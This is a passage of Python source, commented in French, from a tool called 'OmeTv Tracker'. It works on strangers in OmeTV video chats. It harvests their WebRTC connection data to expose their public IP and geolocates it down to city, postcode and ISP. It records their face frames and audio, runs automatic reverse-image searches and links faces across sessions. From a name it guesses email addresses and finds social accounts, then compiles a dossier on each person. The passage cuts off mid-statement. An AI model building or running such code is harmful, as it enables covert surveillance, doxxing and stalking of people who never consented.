            self.own = {"UserId": None}


PLAIN = PlainLog()


# --------------------------------------------------------------------------- #
#  Cache de renseignement — jamais bloquant pour l'UI
# --------------------------------------------------------------------------- #

class IntelCache:
    """Une IP nouvelle = une enquete en fond. L'UI ne doit jamais attendre WHOIS."""

    def __init__(self):
        self.lock = threading.RLock()
        self.data = {}
        self.pending = set()

    def get(self, ip):
        with self.lock:
            return self.data.get(ip)

    def ensure(self, ip):
        ip = (ip or "").strip()
        if not valid_ip(ip) or is_private_ip(ip):
            return
        with self.lock:
            if ip in self.data or ip in self.pending:
                return
            self.pending.add(ip)
        threading.Thread(target=self._work, args=(ip,), daemon=True).start()

    def _work(self, ip):
        try:
            result = ip_intel(ip, deep=False)
        except Exception as exc:
            result = {"ip": ip, "error": "%s: %s" % (type(exc).__name__, exc)}
        with self.lock:
            self.data[ip] = result
            self.pending.discard(ip)

    def snapshot(self):
        with self.lock:
            return {"ready": dict(self.data), "pending": sorted(self.pending)}


INTEL = IntelCache()


TZ_CACHE = {}


def time_at_tz(tz, timeout=4):
    """Heure locale exacte par fuseau, DST comprise.

    zoneinfo exige une base IANA : absente d'un Windows nu et d'un onefile
    PyInstaller sans le paquet tzdata. On interroge alors deux services publics
    et on cache le resultat par fuseau — un appel par session, pas par tick."""
    if tz in TZ_CACHE:
        return TZ_CACHE[tz]
    try:
        from zoneinfo import ZoneInfo
        from datetime import datetime, timezone as dt_timezone
        now = datetime.now(dt_timezone.utc).astimezone(ZoneInfo(tz))
        out = {"time": now.strftime("%H:%M"), "method": "zoneinfo",
               "offset": now.utcoffset().total_seconds() / 3600.0, "tz": tz}
        TZ_CACHE[tz] = out
        return out
    except Exception:
        pass
    for url, pick in (
            ("https://timeapi.io/api/Time/current/zone?timeZone=" + urllib.parse.quote(tz),
             lambda d: d.get("time") or (d.get("dateTime") or "")[11:16]),
            ("https://worldtimeapi.org/api/timezone/" + urllib.parse.quote(tz),
             lambda d: (d.get("datetime") or "")[11:16])):
        for attempt in (0, 1):
            try:
                data = http_json(url, timeout=timeout)
                clock = pick(data)
                if clock and len(clock) >= 5:
                    out = {"time": clock[:5], "method": "api",
                           "offset": data.get("utc_offset") or data.get("currentUtcOffset"),
                           "tz": tz, "source": url.split("/")[2]}
                    TZ_CACHE[tz] = out
                    return out
            except Exception:
                if attempt == 0:
                    time.sleep(0.4)
                continue
    return None


def local_time(tz, lon=None):
    """Heure locale chez lui. Ordre : fuseau exact, API, puis longitude.

    La longitude est le dernier recours : elle ignore les frontieres politiques
    et l'heure d'ete, et le champ `method` le dit."""
    exact = time_at_tz(tz) if tz else None
    if exact:
        return exact
    try:
        offset = int(round(float(lon) / 15.0))
        offset = max(-12, min(14, offset))
        utc_now = time.gmtime(time.time() + offset * 3600)
        return {"time": time.strftime("%H:%M", utc_now), "method": "longitude",
                "offset": offset, "tz": tz,
                "note": "deduit de la longitude, ignorant l'heure d'ete"}
    except (TypeError, ValueError):
        return None


def build_dossier(sid, session, all_sessions):
    """La fiche de la personne en face, et rien d'autre.

    Tout ce qui n'identifie pas la personne est laisse de cote : pas d'endpoint,
    pas de stats de lien, pas de bruit navigateur. Ce qui reste est ce qui la
    decrit, avec pour chaque champ la source et le niveau de certitude."""
    peer = session.get("peer") or {}
    ips = list(peer.get("peer_ips") or session.get("peer_ips") or [])
    fore = session.get("forensics") or {}
    dossier = {
        "session": sid,
        "first_seen": session.get("created"),
        "last_seen": session.get("stats_at") or session.get("updated"),
        "fingerprint": session.get("fingerprint"),
        "client": peer.get("client_guess"),
        "codecs": peer.get("codecs") or [],
        "video": peer.get("video"),
        "dhash": fore.get("dhash"),
        "best_frame": (fore.get("best") or {}).get("file"),
        "frames": session.get("frames") or [],
        "reverse": session.get("reverse") or [],
        "identity": session.get("identity") or {},
        "identity_report": session.get("identity_report") or {},
        "platforms": (session.get("identity_report") or {}).get("platforms") or [],
        "connections": [],
        "emails": [],
        "people_matches": [],
        "confidence": {},
    }

    path = (peer.get("remote") or {}).get("candidate_type")
    dossier["path"] = path
    dossier["path_label"] = {
        "srflx": "direct P2P — son adresse publique est exposee",
        "relay": "relais TURN — un serveur porte la connexion, adresse masquee",
        "host": "reseau local partage",
    }.get(path or "", "inconnu")

    for ip in ips:
        intel = INTEL.get(ip) or {}
        geo = intel.get("geo") or GEO.cache.get(ip) or {}
        bgp = intel.get("bgp") or {}
        rdap = intel.get("rdap") or {}
        whois = intel.get("whois") or {}
        email = intel.get("email") or {}
        asn = (bgp.get("asns") or [{}])[0] if bgp.get("asns") else {}
        dossier["connections"].append({
            "ip": ip,
            "scope": intel.get("scope") or ("public" if not is_private_ip(ip) else "prive"),
            "country": geo.get("country"), "region": geo.get("regionName"),
            "city": geo.get("city"), "zip": geo.get("zip"),
            "isp": geo.get("isp"), "org": geo.get("org") or whois.get("org"),
            "as": geo.get("as"), "as_holder": asn.get("holder"),
            "timezone": geo.get("timezone"),
            "local_time": intel.get("local_time"),
            "rdns": intel.get("reverse_dns") or geo.get("rdns"),
            "proxy": geo.get("proxy"), "hosting": geo.get("hosting"),
            "mobile": geo.get("mobile"),
            "netname": whois.get("netname"),
            "netblock": whois.get("inetnum") or rdap.get("range") or asn.get("prefix"),
            "registrant": rdap.get("name") or whois.get("org"),
            "coords": (geo.get("lat"), geo.get("lon")),
            "pivots": intel.get("pivots") or [],
            "intel_ready": bool(intel),
        })
        for lead in (email.get("leads") or []):
            dossier["emails"].append(dict(lead, ip=ip))

    # chaine identite : nom saisi -> boites plausibles ; pseudo -> plateformes
    report = session.get("identity_report") or {}
    for hit in (report.get("verified") or []):
        dossier["emails"].append({
            "email": hit.get("email"), "kind": "boite plausible, avatar Gravatar existant",
            "source": "nom saisi", "confidence": "a verifier", "ip": None})

    # meme personne ailleurs : dhash proche entre sessions
    if dossier["dhash"]:
        for other_id, other in all_sessions.items():
            if other_id == sid:
                continue
            other_dhash = ((other.get("forensics") or {}).get("dhash"))
            if not other_dhash:
                continue
            distance = hamming(dossier["dhash"], other_dhash)
            if distance <= 6:
                dossier["people_matches"].append({
                    "session": other_id, "dhash": other_dhash, "distance": distance,
                    "when": other.get("created"),
                    "verdict": "meme personne probable" if distance <= 3 else "a verifier",
                })

    # niveau de certitude par bloc — dire ce qui est su, pas ce qui est esperé
    dossier["confidence"] = {
        "ip_publique": "certaine" if any(c["scope"] == "public" for c in dossier["connections"]) else "aucune",
        "geo_ville": "fiable" if any(c.get("city") for c in dossier["connections"]) else "inconnue",
        "fai": "fiable" if any(c.get("isp") for c in dossier["connections"]) else "inconnu",
        "heure_locale": "deduite du fuseau" if any(c.get("local_time") for c in dossier["connections"]) else "inconnue",
        "visage": "capture" if dossier["best_frame"] else "aucune frame nette",
        "email_personnel": "impossible par le reseau — voir chaine visage",
        "compte": "aucun compte OmeTV — chat invite",
    }
    return dossier


# --------------------------------------------------------------------------- #
#  Store
# --------------------------------------------------------------------------- #


class Store:
    def __init__(self):
        self.lock = threading.RLock()
        self.sessions = {}
        self.frames = []
        self.audio = []
        self.notes = []
        self.orphans = []
        self.path = os.path.join(DIRS["sessions"], "state.json")
        self._load()

    def _load(self):
        data = load_json(self.path, {})
        self.sessions = data.get("sessions", {})
        self.frames = data.get("frames", [])
        self.audio = data.get("audio", [])
        self.notes = data.get("notes", [])

    def save(self):
        with self.lock:
            atomic_json(self.path, {
                "sessions": self.sessions, "frames": self.frames,
                "audio": self.audio, "notes": self.notes, "saved": now_iso(),
            })

    def touch(self, sid):
        with self.lock:
            session = self.sessions.setdefault(sid, {
                "id": sid, "created": now_iso(), "updated": now_iso(),
                "candidates": [], "sdp": [], "configs": [], "env": [],
                "peer_ips": [], "local_ips": [], "fingerprint": None,
            })
            session["updated"] = now_iso()
            return session

    def add_candidate(self, sid, cand):
        with self.lock:
            session = self.touch(sid)
            seen = {c.get("raw") for c in session["candidates"]}
            if cand["raw"] in seen:
                return False
            cand["seen"] = now_iso()
            session["candidates"].append(cand)
            remote = cand.get("origin", "").startswith("remote")
            bucket = session["peer_ips"] if remote else session["local_ips"]
            if cand.get("ip") and cand["ip"] not in bucket:
                ours = set(session["local_ips"]) | {GEO.self_ip}
                if remote and cand["ip"] in ours:
                    return True
                bucket.append(cand["ip"])
                if remote:
                    INTEL.ensure(cand["ip"])
            session["fingerprint"] = session_fingerprint(session["candidates"])
            self.save()
            return True

    def _peer_signaling(self, session, sdp):
        """Signaux stables extraits de LEUR description de session."""
        profile = session.setdefault("peer", {})
        sig = profile.setdefault("signaling", {})
        fp = re.search(r"a=fingerprint:(\S+) (\S+)", sdp)
        if fp:
            sig["dtls_fingerprint"] = "%s %s" % fp.groups()
        ufrag = re.search(r"a=ice-ufrag:(\S+)", sdp)
        if ufrag:
            sig["ice_ufrag"] = ufrag.group(1)
        pwd = re.search(r"a=ice-pwd:(\S+)", sdp)
        if pwd:
            sig["ice_pwd_len"] = len(pwd.group(1))
        setup = re.search(r"a=setup:(\S+)", sdp)
        if setup:
            sig["dtls_role"] = setup.group(1)
        media = [name for name, needle in (("audio", "m=audio"), ("video", "m=video"))
                 if needle in sdp]
        if media:
            sig["media"] = media
        codecs = sorted(set(re.findall(r"a=rtpmap:\d+ (\S+)/", sdp)))
        if codecs:
            sig["offered_codecs"] = codecs
            guess = infer_client(codecs)
            if guess:
                profile["client_guess"] = guess

    def _merge_stats(self, profile, data):
        cands = data.get("candidates") or {}
        pair = data.get("pair") or {}
        remote = cands.get(pair.get("remoteCandidateId") or "") or {}
        if remote:
            ip = remote.get("address") or remote.get("ip") or ""
            profile["remote"] = {
                "address": ip or None,
                "port": remote.get("port"),
                "protocol": remote.get("protocol"),
                "candidate_type": remote.get("candidateType"),
                "relay": remote.get("url"),
                "relay_protocol": remote.get("relayProtocol"),
                "related": remote.get("relatedAddress"),
                "network": remote.get("networkType"),
                "address_hidden": not bool(ip),
            }
            if ip and valid_ip(ip) and not is_private_ip(ip) and ip != GEO.self_ip:
                ips = profile.setdefault("peer_ips", [])
                if ip not in ips:
                    ips.append(ip)
                    threading.Thread(target=GEO.lookup, args=(ip,), daemon=True).start()
                    INTEL.ensure(ip)

        if pair:
            link = profile.setdefault("link", {})
            if pair.get("currentRoundTripTime") is not None:
                link["rtt_ms"] = round(pair["currentRoundTripTime"] * 1000, 1)
            if pair.get("bytesReceived") is not None:
                link["bytes_in"] = pair["bytesReceived"]
            if pair.get("bytesSent") is not None:
                link["bytes_out"] = pair["bytesSent"]
            if pair.get("availableOutgoingBitrate"):
                link["out_bitrate_kbps"] = int(pair["availableOutgoingBitrate"] / 1000)

        for entry in data.get("remoteInbound") or []:
            link = profile.setdefault("link", {})
            if entry.get("roundTripTime") is not None:
                link["rtt_ms"] = round(entry["roundTripTime"] * 1000, 1)
            if entry.get("fractionLost") is not None:
                link["loss_pct"] = round(entry["fractionLost"] * 100, 2)
            if entry.get("jitter") is not None:
                link["jitter_ms"] = round(entry["jitter"] * 1000, 2)
            if entry.get("packetsLost") is not None:
                link["packets_lost"] = entry["packetsLost"]

        for entry in data.get("inbound") or []:
            if entry.get("kind") == "video" and entry.get("frameWidth"):
                profile["video"] = {
                    "width": entry.get("frameWidth"),
                    "height": entry.get("frameHeight"),
                    "fps": round(entry.get("framesPerSecond") or 0, 1),
                    "packets_lost": entry.get("packetsLost"),
                    "packets_received": entry.get("packetsReceived"),
                }

        transport = data.get("transport") or {}
        if transport:
            profile["transport"] = {
                "state": transport.get("dtlsState"),
                "dtls": transport.get("dtlsCipher"),
                "srtp": transport.get("srtpCipher"),
            }

        codecs = data.get("codecs") or {}
        mimes = set(profile.get("codecs") or [])
        for entry in (data.get("inbound") or []) + (data.get("remoteInbound") or []):
            codec = codecs.get(entry.get("codecId") or "")
            if codec and codec.get("mimeType"):
                mimes.add(codec["mimeType"])
        if mimes:
            profile["codecs"] = sorted(mimes)
            profile["client_guess"] = infer_client(profile["codecs"])

    def set_identity(self, sid, first=None, last=None, pseudo=None):
        """Enregistre les elements d'identite et lance la resolution en fond.

        Rien ici ne devine : le nom vient d'une observation (visage reconnu,
        pseudo affiche, conversation). La fonction transforme ce nom en
        candidats techniques verifiables."""
        sid = str(sid or "default")[:64]
        identity = {"first": (first or "").strip() or None,
                    "last": (last or "").strip() or None,
                    "pseudo": (pseudo or "").strip().lstrip("@") or None,
                    "ts": now_iso()}
        with self.lock:
            session = self.touch(sid)
            session["identity"] = identity
            session.pop("identity_report_pending", None)
            session["identity_report_pending"] = True
            self.save()
        threading.Thread(target=self._resolve_identity, args=(sid, identity), daemon=True).start()
        return {"ok": True, "session": sid, "identity": identity}

    def _resolve_identity(self, sid, identity):
        try:
            report = identity_resolve(identity.get("first"), identity.get("last"),
                                      identity.get("pseudo"))
        except Exception as exc:
            report = {"error": "%s: %s" % (type(exc).__name__, exc), "summary": {},
                      "platforms": [], "verified": [], "checked": [], "candidates": []}
        with self.lock:
            session = self.touch(sid)
            session["identity_report"] = report
            session.pop("identity_report_pending", None)
            self.save()

    def add(self, payload):
        ptype = payload.get("type")
        data = payload.get("data") or {}
        sid = str(data.get("id") or payload.get("id") or "default")[:64]
        with self.lock:
            if ptype == "pc":
                session = self.touch(sid)
                config = data.get("config") or {}
                servers = config.get("iceServers") or []
                if servers:
                    session["ice_servers"] = servers
                    session["ice_policy"] = config.get("iceTransportPolicy")
                self.save()
                return {"ok": True, "session": sid}
            if ptype == "stats":
                session = self.touch(sid)
                profile = session.setdefault("peer", {})
                self._merge_stats(profile, data)
                session["stats_at"] = now_iso()
                self.save()
                return {"ok": True, "session": sid}
            if ptype == "ice":
                cand = parse_candidate(data.get("candidate", ""), data.get("origin", "remote"))
                if not cand:
                    return {"ok": False, "reason": "candidat illisible"}
                added = self.add_candidate(sid, cand)
                return {"ok": True, "added": added, "session": sid}
            if ptype == "sdp":
                parsed = parse_sdp(data.get("sdp", ""), data.get("origin", "remote"))
                for cand in parsed:
                    self.add_candidate(sid, cand)
                session = self.touch(sid)
                session["sdp"].append({"kind": data.get("kind"), "ts": now_iso(),
                                       "preview": (data.get("sdp") or "")[:4000]})
                if (data.get("origin") or "remote").startswith("remote"):
                    self._peer_signaling(session, data.get("sdp") or "")
                self.save()
                return {"ok": True, "parsed": len(parsed), "session": sid}
            if ptype == "pc":
                session = self.touch(sid)
                session["configs"].append({"config": data.get("config"), "ts": now_iso()})
                self.save()
                return {"ok": True, "session": sid}
            if ptype == "env":
                session = self.touch(sid)
                session["env"].append({"ua": payload.get("ua"), "href": payload.get("href"),
                                       "ts": now_iso(), "data": data})
                self.save()
                return {"ok": True, "session": sid}
            if ptype == "note":
                self.notes.append({"ts": now_iso(), "text": str(data.get("text"))[:2000],
                                   "session": sid})
                self.save()
                return {"ok": True}
        return {"ok": False, "reason": "type inconnu"}

    def add_frame(self, sid, data_url, label):
        header, _, b64 = data_url.partition(",")
        if not b64:
            return {"ok": False, "reason": "dataurl vide"}
        raw = base64.b64decode(b64[:12_000_000])
        if len(raw) < 500:
            return {"ok": False, "reason": "frame trop petite"}
        name = "frame_%s_%s_%s.png" % (re.sub(r"[^A-Za-z0-9]", "", sid)[:16], stamp(), label or "0")
        path = os.path.join(DIRS["frames"], name)
        with open(path, "wb") as fh:
            fh.write(raw)
        entry = {"session": sid, "file": name, "ts": now_iso(), "bytes": len(raw),
                 "label": label, "path": path}
        try:
            sig = image_signature(raw)
            entry.update({"dhash": sig["dhash"], "width": sig["width"],
                          "height": sig["height"], "skin_pct": sig["skin_pct"],
                          "sharpness": sig["sharpness"], "palette": sig["palette"]})
            # un visage occupe typiquement 8-60 % de la frame ; hors bornes = decor
            face_bonus = 1.0 + min(2.0, sig["skin_pct"] / 25.0) if 3 <= sig["skin_pct"] <= 65 else 1.0
            entry["score"] = round(sig["sharpness"] * face_bonus *
                                   min(2.0, max(0.3, sig["width"] / 480.0)), 2)
        except Exception as exc:
            entry["forensics_error"] = type(exc).__name__
        with self.lock:
            self.frames.append(entry)
            session = self.touch(sid)
            session.setdefault("frames", []).append(name)
            if entry.get("dhash"):
                prev = (session.get("forensics") or {}).get("dhash")
                entry["dup"] = bool(prev and hamming(prev, entry["dhash"]) <= 3)
                fore = session.setdefault("forensics", {})
                fore["dhash"] = entry["dhash"]
                fore["last"] = entry.get("ts")
                best = fore.get("best") or {"score": -1}
                if entry.get("score", 0) > best.get("score", -1) and not entry.get("dup"):
                    fore["best"] = {"file": name, "score": entry["score"],
                                    "width": entry.get("width"), "height": entry.get("height"),
                                    "skin_pct": entry.get("skin_pct")}
            self.save()
            launch_reverse = (not session.get("reverse")
                              and not session.get("reverse_pending")
                              and entry.get("score", 0) >= 6
                              and not entry.get("dup"))
            if launch_reverse:
                session["reverse_pending"] = True
        if launch_reverse:
            threading.Thread(target=self._auto_reverse, args=(sid, path), daemon=True).start()
        return {"ok": True, "file": name, "score": entry.get("score")}

    def _auto_reverse(self, sid, path):
        """Reverse image automatique sur la premiere frame jugee nette.

        Une seule fois par session : les moteurs rate-limitent vite et la
        meilleure frame est de toute facon remplacee plus tard."""
        try:
            result = reverse_image(path)
        except Exception as exc:
            result = {"engines": [], "error": "%s: %s" % (type(exc).__name__, exc)}
        with self.lock:
            session = self.touch(sid)
            session.setdefault("reverse", []).append({
                "file": os.path.basename(path),
                "ts": now_iso(),
                "engines": result.get("engines") or [],
                "error": result.get("error"),
            })
            session.pop("reverse_pending", None)
            self.save()

    def add_audio(self, sid, data_url, n):
        header, _, b64 = data_url.partition(",")
        if not b64:
            return {"ok": False, "reason": "vide"}
        raw = base64.b64decode(b64[:24_000_000])
        if len(raw) < 200:
            return {"ok": False, "reason": "audio trop court"}
        name = "audio_%s_%s_%s.webm" % (re.sub(r"[^A-Za-z0-9]", "", sid)[:16], stamp(), n or "0")
        path = os.path.join(DIRS["audio"], name)
        with open(path, "wb") as fh:
            fh.write(raw)
        entry = {"session": sid, "file": name, "ts": now_iso(), "bytes": len(raw), "path": path}
        with self.lock:
            self.audio.append(entry)
            self.save()
        return {"ok": True, "file": name}

    def snapshot(self):
        with self.lock:
            sessions = json.loads(json.dumps(self.sessions))
        for session in sessions.values():
            session["pivots"] = {}
            for ip in session.get("peer_ips", []):
                session["pivots"][ip] = {
                    "geo": GEO.cache.get(ip) or {},
                    "links": build_pivots(ip),
                }
            peer = session.get("peer") or {}
            peer.setdefault("peer_ips", session.get("peer_ips", []))
            profile = {}
            for ip in peer.get("peer_ips", []):
                INTEL.ensure(ip)
                profile[ip] = {
                    "geo": GEO.cache.get(ip) or {},
                    "links": build_pivots(ip),
                }
            session["peer_profile"] = profile
        for sid, session in sessions.items():
            session["dossier"] = build_dossier(sid, session, sessions)
        return {
            "version": VERSION, "self_ip": GEO.self_ip, "root": ROOT,
            "sessions": sessions, "frames": self.frames[-60:],
            "audio": self.audio[-20:], "notes": self.notes[-50:],
            "autoinject": AUTO.status_json(),
            "intel_pending": INTEL.snapshot()["pending"],
            "counts": {"sessions": len(sessions), "frames": len(self.frames),
                       "audio": len(self.audio)},
        }

    def report_json(self):
        snap = self.snapshot()
        payload = {
            "generated": now_iso(), "version": VERSION,
            "self_ip": GEO.self_ip,
            "sessions": snap["sessions"],
            "frames": [f for f in self.frames if f.get("dhash")],
            "signals": SIGNALS.snapshot(),
            "geocache": GEO.cache,
        }
        path = os.path.join(DIRS["reports"], "rapport_%s.json" % stamp())
        atomic_json(path, payload)
        return path

    def report_html(self):
        """Rapport autonome : tout inline, aucune dependance pour le lire."""
        snap = self.snapshot()
        html_esc = lambda v: (str(v).replace("&", "&amp;").replace("<", "&lt;")
                              .replace(">", "&gt;").replace('"', "&quot;")
                              if v not in (None, "", "None") else "")
        parts = ["<!doctype html><meta charset=utf-8><title>OmeTv Tracker - rapport</title>",
                 "<style>body{background:#0b0e11;color:#c8d3dc;font:13px/1.55 ui-monospace,Consolas,monospace;margin:0;padding:24px}",
                 "h1{font-size:18px;color:#5ad1ff;letter-spacing:2px}h2{font-size:14px;color:#5ad1ff;margin-top:28px;border-bottom:1px solid #1c252e;padding-bottom:4px}",
                 "h3{font-size:12px;color:#8ea3b4;margin:14px 0 4px}table{border-collapse:collapse;margin:6px 0}",
                 "td,th{padding:2px 10px 2px 0;text-align:left;vertical-align:top;font-size:12px}th{color:#5f7383;font-weight:400}",
                 "a{color:#5ad1ff}.k{color:#5f7383}.grid{display:grid;grid-template-columns:150px 1fr;gap:1px 12px}",
                 "img{width:220px;border:1px solid #1c252e;border-radius:3px;margin:4px 4px 0 0}pre{white-space:pre-wrap;font-size:11px;color:#8ea3b4;background:#0e1318;padding:8px;border-radius:4px}</style>",
                 "<h1>OMETV TRACKER - RAPPORT</h1>",
                 "<div class=grid><div class=k>genere</div><div>%s</div>" % now_iso(),
                 "<div class=k>version</div><div>%s</div>" % VERSION,
                 "<div class=k>ip publique locale</div><div>%s</div>" % html_esc(GEO.self_ip or "inconnue"),
                 "<div class=k>sessions</div><div>%d</div>" % snap["counts"]["sessions"],
                 "<div class=k>frames</div><div>%d</div>" % snap["counts"]["frames"],
                 "</div>"]
        dossiers = [(sid, s.get("dossier") or {}) for sid, s in snap["sessions"].items()
                    if (s.get("dossier") or {}).get("connections") or (s.get("dossier") or {}).get("frames")]
        for sid, d in dossiers:
            parts.append("<h2>personne en face — %s</h2>" % html_esc(sid))
            best = d.get("best_frame")
            if best:
                path = os.path.join(DIRS["frames"], best)
                if os.path.isfile(path):
                    try:
                        with open(path, "rb") as fh:
                            b64 = base64.b64encode(fh.read()).decode()
                        parts.append('<img src="data:image/png;base64,%s" style="width:320px">' % b64)
                    except OSError:
                        pass
            head = [("vu le", d.get("first_seen")), ("derniere donnee", d.get("last_seen")),
                    ("empreinte visage", d.get("dhash")),
                    ("empreinte session", d.get("fingerprint")),
                    ("client", d.get("client")),
                    ("chemin", d.get("path_label")),
                    ("codecs", ", ".join(d.get("codecs") or []) or None),
                    ("video", ("%sx%s @ %s fps" % (d["video"].get("width"), d["video"].get("height"),
                                                   d["video"].get("fps"))) if d.get("video") else None)]
            parts.append("<div class=grid>")
            for key, val in head:
                if val not in (None, "", "None"):
                    parts.append("<div class=k>%s</div><div>%s</div>" % (key, html_esc(val)))
            parts.append("</div>")

            matches = d.get("people_matches") or []
            if matches:
                parts.append("<h3>meme personne, autre session</h3><table>")
                for match in matches:
                    parts.append("<tr><td>%s</td><td>%s</td><td class=k>%s (distance %s)</td></tr>" % (
                        html_esc(match.get("session")), html_esc(match.get("when")),
                        html_esc(match.get("verdict")), html_esc(match.get("distance"))))
                parts.append("</table>")

            emails = d.get("emails") or []
            parts.append("<h3>contacts relies a sa connexion</h3>")
            if emails:
                parts.append("<table><tr><th>email</th><th>nature</th><th>source</th><th>fiabilite</th></tr>")
                for lead in emails:
                    parts.append("<tr><td>%s</td><td>%s</td><td class=k>%s</td><td>%s</td></tr>" % (
                        html_esc(lead.get("email")), html_esc(lead.get("kind")),
                        html_esc(lead.get("source")), html_esc(lead.get("confidence"))))
                parts.append("</table>")
            else:
                parts.append("<div class=k>aucun contact reseau — bloc prive, WHOIS muet, ou enquete en cours</div>")
            parts.append("<div class=k style='margin-top:4px'>un email personnel ne transite jamais par le "
                         "protocole OmeTV : ces boites sont celles du reseau qui heberge la connexion.</div>")

            ident = d.get("identity") or {}
            report = d.get("identity_report") or {}
            if ident or report:
                parts.append("<h3>identite connue — chaine nom vers compte</h3>")
                parts.append("<div class=grid>")
                for key, val in (("prenom", ident.get("first")), ("nom", ident.get("last")),
                                 ("pseudo", ident.get("pseudo"))):
                    if val:
                        parts.append("<div class=k>%s</div><div>%s</div>" % (key, html_esc(val)))
                summary = report.get("summary") or {}
                for key, val in (("candidats email", summary.get("candidats")),
                                 ("avatars existants", summary.get("verifiees_gravatar")),
                                 ("plateformes presentes", summary.get("plateformes_presentes"))):
                    if val is not None:
                        parts.append("<div class=k>%s</div><div>%s</div>" % (key, html_esc(val)))
                parts.append("</div>")
                plats = d.get("platforms") or []
                if plats:
                    parts.append("<table><tr><th>plateforme</th><th>page</th></tr>")
                    for hit in plats:
                        parts.append('<tr><td>%s</td><td><a href="%s">%s</a></td></tr>' % (
                            html_esc(hit.get("site")), html_esc(hit.get("url")),
                            html_esc(hit.get("url"))))
                    parts.append("</table>")
                if report.get("verified"):
                    parts.append("<table><tr><th>email (avatar existant)</th></tr>")
                    for hit in report["verified"]:
                        parts.append("<tr><td>%s</td></tr>" % html_esc(hit.get("email")))
                    parts.append("</table>")

            for conn in (d.get("connections") or []):
                parts.append("<h3>%s</h3><div class=grid>" % html_esc(conn.get("ip")))
                coords = conn.get("coords") or (None, None)
                fields = [("pays", conn.get("country")), ("region", conn.get("region")),
                          ("ville", conn.get("city")), ("code postal", conn.get("zip")),
                          ("coordonnees", ("%s, %s" % coords) if coords[0] is not None else None),
                          ("FAI", conn.get("isp")), ("organisme", conn.get("org")),
                          ("AS", conn.get("as")), ("proprietaire AS", conn.get("as_holder")),
                          ("bloc", conn.get("netblock")), ("netname", conn.get("netname")),
                          ("fuseau", conn.get("timezone")),
                          ("heure chez lui", ((conn.get("local_time") or {}).get("time"))),
                          ("methode heure", ((conn.get("local_time") or {}).get("method"))),
                          ("rDNS", conn.get("rdns")),
                          ("proxy", conn.get("proxy")), ("hebergeur", conn.get("hosting")),
                          ("mobile", conn.get("mobile"))]
                for key, val in fields:
                    if val not in (None, "", "None"):
                        parts.append("<div class=k>%s</div><div>%s</div>" % (key, html_esc(val)))
                parts.append("</div>")
                pivots = conn.get("pivots") or []
                if pivots:
                    parts.append("<div>" + " &middot; ".join(
                        '<a href="%s">%s</a>' % (html_esc(p["url"]), html_esc(p["name"]))
                        for p in pivots) + "</div>")

            reverse = d.get("reverse") or []
            if reverse:
                parts.append("<h3>reverse image</h3>")
                for entry in reverse:
                    for engine in (entry.get("engines") or []):
                        if engine.get("url"):
                            parts.append('<div><a href="%s">%s</a> — %s</div>' % (
                                html_esc(engine["url"]), html_esc(engine.get("engine")),
                                html_esc(entry.get("file"))))
                        elif engine.get("error"):
                            parts.append("<div class=k>%s : %s</div>" % (
                                html_esc(engine.get("engine")), html_esc(engine["error"])))

            conf = d.get("confidence") or {}
            if conf:
                parts.append("<h3>niveau de certitude</h3><div class=grid>")
                for key, val in conf.items():
                    parts.append("<div class=k>%s</div><div>%s</div>" % (
                        html_esc(key.replace("_", " ")), html_esc(val)))
                parts.append("</div>")

            frames = d.get("frames") or []
            if frames:
                parts.append("<h3>frames</h3>")
                for name in frames[:12]:
                    path = os.path.join(DIRS["frames"], name)
                    if not os.path.isfile(path):
                        continue
                    try:
                        with open(path, "rb") as fh:
                            b64 = base64.b64encode(fh.read()).decode()
                    except OSError:
                        continue
                    mark = " [meilleure]" if name == best else ""
                    parts.append('<a href="/frames/%s"><img src="data:image/png;base64,%s"></a><div class=k>%s%s</div>'
                                 % (html_esc(name), b64, html_esc(name), mark))

        # annexe technique : la connexion, pas la personne — gardee pour verification
        sig = SIGNALS.snapshot()
        if sig["ws"] or sig["keys"] or sig["hosts"]:
            parts.append("<h2>annexe technique — sa connexion aux serveurs</h2>")
        if sig["ws"]:
            parts.append("<table><tr><th>endpoint</th><th>frames</th><th>octets</th><th>statut</th></tr>")
            for url, meta in sig["ws"].items():
                status = ((meta.get("response") or {}).get("status")
                          or (meta.get("request") or {}).get("status") or "-")
                parts.append("<tr><td>%s</td><td>%s</td><td>%s</td><td>%s</td></tr>" % (
                    html_esc(url), meta.get("frames", 0), meta.get("bytes", 0), html_esc(status)))
            parts.append("</table>")
        if sig["keys"]:
            parts.append("<h3>champs extraits</h3><table>")
            for key, values in sorted(sig["keys"].items()):
                parts.append("<tr><td class=k>%s</td><td>%s</td></tr>" % (
                    html_esc(key), html_esc(" | ".join(str(v) for v in values[:8]))))
            parts.append("</table>")
        if sig["hosts"]:
            parts.append("<h3>hotes contactes par la page</h3><table><tr><th>hote</th><th>requetes</th><th>types</th></tr>")
            for host, meta in sorted(sig["hosts"].items(), key=lambda kv: -kv[1]["count"])[:40]:
                kinds = ", ".join("%s=%d" % (k, v) for k, v in (meta.get("kinds") or {}).items())
                parts.append("<tr><td>%s</td><td>%s</td><td class=k>%s</td></tr>" % (
                    html_esc(host), meta["count"], html_esc(kinds)))
            parts.append("</table>")
        body = "\n".join(parts)
        path = os.path.join(DIRS["reports"], "rapport_%s.html" % stamp())
        with open(path, "w", encoding="utf-8") as fh:
            fh.write(body)
        return path

    def report_markdown(self):
        snap = self.snapshot()
        lines = ["# OmeTv Tracker - rapport", "",
                 "- Genere: %s" % now_iso(),
                 "- Version: %s" % VERSION,
                 "- IP publique locale: %s" % (GEO.self_ip or "inconnue"),
                 "- Sessions: %d" % snap["counts"]["sessions"], ""]
        for sid, session in snap["sessions"].items():
            d = session.get("dossier") or {}
            if not (d.get("connections") or d.get("frames")):
                continue
            lines += ["## Personne en face — `%s`" % sid, "",
                      "- Vu le: %s" % d.get("first_seen"),
                      "- Derniere donnee: %s" % d.get("last_seen"),
                      "- Empreinte visage: `%s`" % (d.get("dhash") or "n/a"),
                      "- Empreinte session: `%s`" % (d.get("fingerprint") or "n/a"),
                      "- Chemin: %s" % d.get("path_label"),
                      "- Client: %s" % (d.get("client") or "n/a"),
                      "- Codecs: %s" % (", ".join(d.get("codecs") or []) or "n/a"),
                      "- Meilleure frame: %s" % (d.get("best_frame") or "aucune"), ""]
            for match in (d.get("people_matches") or []):
                lines.append("- Meme personne: session `%s` du %s — %s (distance %s)" % (
                    match.get("session"), match.get("when"), match.get("verdict"),
                    match.get("distance")))
            if d.get("people_matches"):
                lines.append("")
            lines.append("### Contacts relies a sa connexion")
            if d.get("emails"):
                lines += ["", "| email | nature | source | fiabilite |", "|---|---|---|---|"]
                for lead in d["emails"]:
                    lines.append("| %s | %s | %s | %s |" % (
                        lead.get("email"), lead.get("kind"), lead.get("source"),
